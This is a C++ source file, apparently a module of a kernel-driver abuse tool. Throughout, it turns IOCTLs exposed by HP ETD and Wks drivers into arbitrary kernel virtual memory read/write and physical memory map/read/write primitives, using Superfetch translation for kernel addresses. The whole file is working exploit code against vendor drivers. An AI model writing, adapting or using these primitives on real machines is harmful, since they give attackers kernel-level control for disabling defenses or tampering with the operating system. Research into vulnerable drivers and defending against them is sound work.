/*******************************************************************************
*
*  (C) COPYRIGHT AUTHORS, 2023 - 2026
*
*  TITLE:       HP.CPP
*
*  VERSION:     1.50
*
*  DATE:        24 Sep 2026
*
*  Hewlett Packard driver routines.
*
* THIS CODE AND INFORMATION IS PROVIDED "AS IS" WITHOUT WARRANTY OF
* ANY KIND, EITHER EXPRESSED OR IMPLIED, INCLUDING BUT NOT LIMITED
* TO THE IMPLIED WARRANTIES OF MERCHANTABILITY AND/OR FITNESS FOR A
* PARTICULAR PURPOSE.
*
*******************************************************************************/

#include "global.h"
#include "idrv/hp.h"

/*
* HpEtdReadVirtualMemory
*
* Purpose:
*
* Read virtual memory via HP ETD driver.
*
*/
_Success_(return != FALSE)
BOOL WINAPI HpEtdReadVirtualMemory(
    _In_ HANDLE DeviceHandle,
    _In_ ULONG_PTR VirtualAddress,
    _Out_writes_bytes_(NumberOfBytes) PVOID Buffer,
    _In_ ULONG NumberOfBytes)
{
    PBYTE BufferPtr = (PBYTE)Buffer;
    ULONG_PTR virtAddress = VirtualAddress;
    ULONG readBytes = 0;
    HP_VMEM_REQUEST request;

    for (ULONG i = 0; i < NumberOfBytes; i++) {

        RtlSecureZeroMemory(&request, sizeof(request));

        request.Source = virtAddress;
        request.Granularity = HpByte;

        if (!supCallDriver(DeviceHandle, IOCTL_HP_READ_VMEM,
            &request, sizeof(request),
            &request, sizeof(request)))
        {
            break;
        }

        BufferPtr[i] = request.InputOutput.ValueByType.vtByte;
        virtAddress += sizeof(BYTE);
        readBytes += sizeof(BYTE);
    }

    return (readBytes == NumberOfBytes);
}

/*
* HpEtdWriteVirtualMemory
*
* Purpose:
*
* Write virtual memory via HP ETD driver.
*
*/
_Success_(return != FALSE)
BOOL WINAPI HpEtdWriteVirtualMemory(
    _In_ HANDLE DeviceHandle,
    _In_ ULONG_PTR VirtualAddress,
    _In_reads_bytes_(NumberOfBytes) PVOID Buffer,
    _In_ ULONG NumberOfBytes
)
{
    PBYTE BufferPtr = (PBYTE)Buffer;

    ULONG_PTR virtAddress = VirtualAddress;
    ULONG writeBytes = 0;
    HP_VMEM_REQUEST request;

    for (ULONG i = 0; i < NumberOfBytes; i++) {

        RtlSecureZeroMemory(&request, sizeof(request));

        request.Source = virtAddress;
        request.Granularity = HpByte;
        request.InputOutput.ValueByType.vtByte = BufferPtr[i];

        if (!supCallDriver(DeviceHandle, IOCTL_HP_WRITE_VMEM,
            &request, sizeof(request),
            NULL, 0))
        {
            break;
        }

        virtAddress += sizeof(BYTE);
        writeBytes += sizeof(BYTE);
    }

    return (writeBytes == NumberOfBytes);
}

/*
* HpWksMapPhysicalMemory
*
* Purpose:
*
* Map physical memory range into caller address space through
* IOCTL_HP_WKS_MAP_VMEM. Driver completes request with Information = 0x20.
*
*/
BOOL HpWksMapPhysicalMemory(
    _In_ HANDLE DeviceHandle,
    _In_ ULONG_PTR PhysicalAddress,
    _In_ ULONG NumberOfBytes,
    _Out_ PHPWKS_MAP_OUTPUT MapOutput)
{
    HPWKS_MAP_INPUT request;

    RtlSecureZeroMemory(MapOutput, sizeof(HPWKS_MAP_OUTPUT));

    if (NumberOfBytes == 0 || PhysicalAddress == 0)
        return FALSE;

    request.PhysicalAddress.QuadPart = PhysicalAddress;
    request.NumberOfBytes = NumberOfBytes;

    return supCallDriver(DeviceHandle,
        IOCTL_HP_WKS_MAP_VMEM,
        &request,
        sizeof(HPWKS_MAP_INPUT),
        MapOutput,
        sizeof(HPWKS_MAP_OUTPUT));
}

/*
* HpWksUnmapPhysicalMemory
*
* Purpose:
*
* Release mapping created by IOCTL_HP_WKS_MAP_VMEM through
* IOCTL_HP_WKS_UNMAP_VMEM.
*
*/
VOID HpWksUnmapPhysicalMemory(
    _In_ HANDLE DeviceHandle,
    _In_ ULONG NumberOfBytes,
    _Inout_ PHPWKS_MAP_OUTPUT MapOutput)
{
    MapOutput->NumberOfBytes = NumberOfBytes;

    supCallDriver(DeviceHandle,
        IOCTL_HP_WKS_UNMAP_VMEM,
        MapOutput,
        sizeof(HPWKS_MAP_OUTPUT),
        NULL,
        0);

    RtlSecureZeroMemory(MapOutput, sizeof(HPWKS_MAP_OUTPUT));
}

/*
* HpWksReadPhysicalMemory
*
* Purpose:
*
* Read physical memory through IOCTL_HP_WKS_MAP_VMEM and user mode copy.
*
*/
_Success_(return != FALSE)
BOOL HpWksReadPhysicalMemory(
    _In_ HANDLE DeviceHandle,
    _In_ ULONG_PTR PhysicalAddress,
    _Out_writes_bytes_(NumberOfBytes) PVOID Buffer,
    _In_ ULONG NumberOfBytes
)
{
    BOOL bResult = FALSE;
    DWORD dwError = ERROR_SUCCESS;
    HPWKS_MAP_OUTPUT mapOutput;

    if (Buffer == NULL || NumberOfBytes == 0) {
        SetLastError(ERROR_INVALID_PARAMETER);
        return FALSE;
    }

    if (HpWksMapPhysicalMemory(DeviceHandle,
        PhysicalAddress,
        NumberOfBytes,
        &mapOutput))
    {
        if (mapOutput.UserAddress) {

            __try {
                RtlCopyMemory(Buffer, mapOutput.UserAddress, NumberOfBytes);
                bResult = TRUE;
            }
            __except (EXCEPTION_EXECUTE_HANDLER) {
                bResult = FALSE;
                dwError = GetExceptionCode();
            }

        }
        else {
            dwError = ERROR_NOT_FOUND;
        }

        HpWksUnmapPhysicalMemory(DeviceHandle, NumberOfBytes, &mapOutput);
    }
    else {
        dwError = GetLastError();
    }

    SetLastError(dwError);
    return bResult;
}

/*
* HpWksWritePhysicalMemory
*
* Purpose:
*
* Write to physical memory through IOCTL_HP_WKS_MAP_VMEM and user mode copy.
*
*/
_Success_(return != FALSE)
BOOL HpWksWritePhysicalMemory(
    _In_ HANDLE DeviceHandle,
    _In_ ULONG_PTR PhysicalAddress,
    _In_reads_bytes_(NumberOfBytes) PVOID Buffer,
    _In_ ULONG NumberOfBytes
)
{
    BOOL bResult = FALSE;
    DWORD dwError = ERROR_SUCCESS;
    HPWKS_MAP_OUTPUT mapOutput;

    if (Buffer == NULL || NumberOfBytes == 0) {
        SetLastError(ERROR_INVALID_PARAMETER);
        return FALSE;
    }

    if (HpWksMapPhysicalMemory(DeviceHandle,
        PhysicalAddress,
        NumberOfBytes,
        &mapOutput))
    {
        if (mapOutput.UserAddress) {

            __try {
                RtlCopyMemory(mapOutput.UserAddress, Buffer, NumberOfBytes);
                bResult = TRUE;
            }
            __except (EXCEPTION_EXECUTE_HANDLER) {
                bResult = FALSE;
                dwError = GetExceptionCode();
            }

        }
        else {
            dwError = ERROR_NOT_FOUND;
        }

        HpWksUnmapPhysicalMemory(DeviceHandle, NumberOfBytes, &mapOutput);
    }
    else {
        dwError = GetLastError();
    }

    SetLastError(dwError);
    return bResult;
}

/*
* HpWksVirtualToPhysical
*
* Purpose:
*
* Translate virtual address to the physical.
*
*/
BOOL WINAPI HpWksVirtualToPhysical(
    _In_ HANDLE DeviceHandle,
    _In_ ULONG_PTR VirtualAddress,
    _Out_ ULONG_PTR * PhysicalAddress
)
{
    UNREFERENCED_PARAMETER(DeviceHandle);

    return supVirtualToPhysicalWithSuperfetch(VirtualAddress, PhysicalAddress);
}

/*
* HpWksReadKernelVirtualMemory
*
* Purpose:
*
* Read kernel virtual memory via Superfetch translation + physical memory read.
*
*/
BOOL WINAPI HpWksReadKernelVirtualMemory(
    _In_ HANDLE DeviceHandle,
    _In_ ULONG_PTR Address,
    _In_ PVOID Buffer,
    _In_ ULONG NumberOfBytes
)
{
    return supReadKernelVirtualMemoryWithSuperfetch(DeviceHandle,
        Address,
        Buffer,
        NumberOfBytes,
        HpWksReadPhysicalMemory);
}

/*
* HpWksWriteKernelVirtualMemory
*
* Purpose:
*
* Write kernel virtual memory via Superfetch translation + physical memory write.
*
*/
BOOL WINAPI HpWksWriteKernelVirtualMemory(
    _In_ HANDLE DeviceHandle,
    _In_ ULONG_PTR Address,
    _In_ PVOID Buffer,
    _In_ ULONG NumberOfBytes
)
{
    return supWriteKernelVirtualMemoryWithSuperfetch(DeviceHandle,
        Address,
        Buffer,
        NumberOfBytes,
        HpWksWritePhysicalMemory);
}
